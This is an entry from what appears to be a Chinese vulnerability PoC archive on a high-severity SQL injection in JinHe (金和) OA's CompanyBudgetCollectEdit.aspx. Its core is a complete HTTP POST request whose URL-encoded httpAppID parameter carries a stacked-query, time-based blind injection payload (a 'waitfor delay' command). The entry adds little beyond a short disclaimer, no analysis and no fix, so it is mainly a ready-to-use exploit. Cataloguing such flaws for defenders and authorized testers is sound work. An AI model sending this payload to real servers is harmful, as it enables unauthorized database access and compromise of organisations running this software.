---
title: 金和OA CompanyBudgetCollectEdit.aspx SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 金和
product: 金和OA
published: '2025-12-24'
poc: Public
language: http
source: https://vip.vulbox.com/detail/2003710489615536128
biupoc_url: https://poc.biu.life/ti/cAuVKNp1Vtkr1KYE0DHcklOF1sPXgqGwPYH3OtCO-fbvy83E9qKc4oiV8D-qC5orlJ2xDukE5SVpYdRFAM8gd7K08AhquaX1VVsd_tzVtg
references:
- https://mrxn.net/jswz/jhsoft-CompanyBudgetCollectEdit-sqli.html
- https://www.ddpoc.com/DVB-2025-10530.html
- https://mrxn.net/jswz/jhsoft-CompanyBudgetCollect-sqli.html
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/4
---

# 金和OA CompanyBudgetCollectEdit.aspx SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/cAuVKNp1Vtkr1KYE0DHcklOF1sPXgqGwPYH3OtCO-fbvy83E9qKc4oiV8D-qC5orlJ2xDukE5SVpYdRFAM8gd7K08AhquaX1VVsd_tzVtg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：金和OA
- **收录日期**：2025-12-24
- **PoC 状态**：Public

## 描述

金和OA CompanyBudgetCollectEdit.aspx SQL注入漏洞

## PoC

```http
POST /c6/JHSoft.Web.CostControl/Collect/CompanyBudgetCollectEdit.aspx/ HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 95
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Accept: */*
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/116.0.5845.111 Safari/537.36

httpAppID=%31%3b%20%77%61%69%74%66%6f%72%20%64%65%6c%61%79%27%30%3a%30%3a%36%27%2d%2d&httpOID=1
```

独立文件：[`pocs/2025/2025_金和oa-companybudgetcollectedit-aspx-sql注入漏洞.http`](../../pocs/2025/2025_金和oa-companybudgetcollectedit-aspx-sql注入漏洞.http)


## 参考链接

- 来源：https://vip.vulbox.com/detail/2003710489615536128
- https://mrxn.net/jswz/jhsoft-CompanyBudgetCollectEdit-sqli.html
- https://www.ddpoc.com/DVB-2025-10530.html
- https://mrxn.net/jswz/jhsoft-CompanyBudgetCollect-sqli.html
- https://zhuanlan.zhihu.com/p/1990942848875528611
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/4
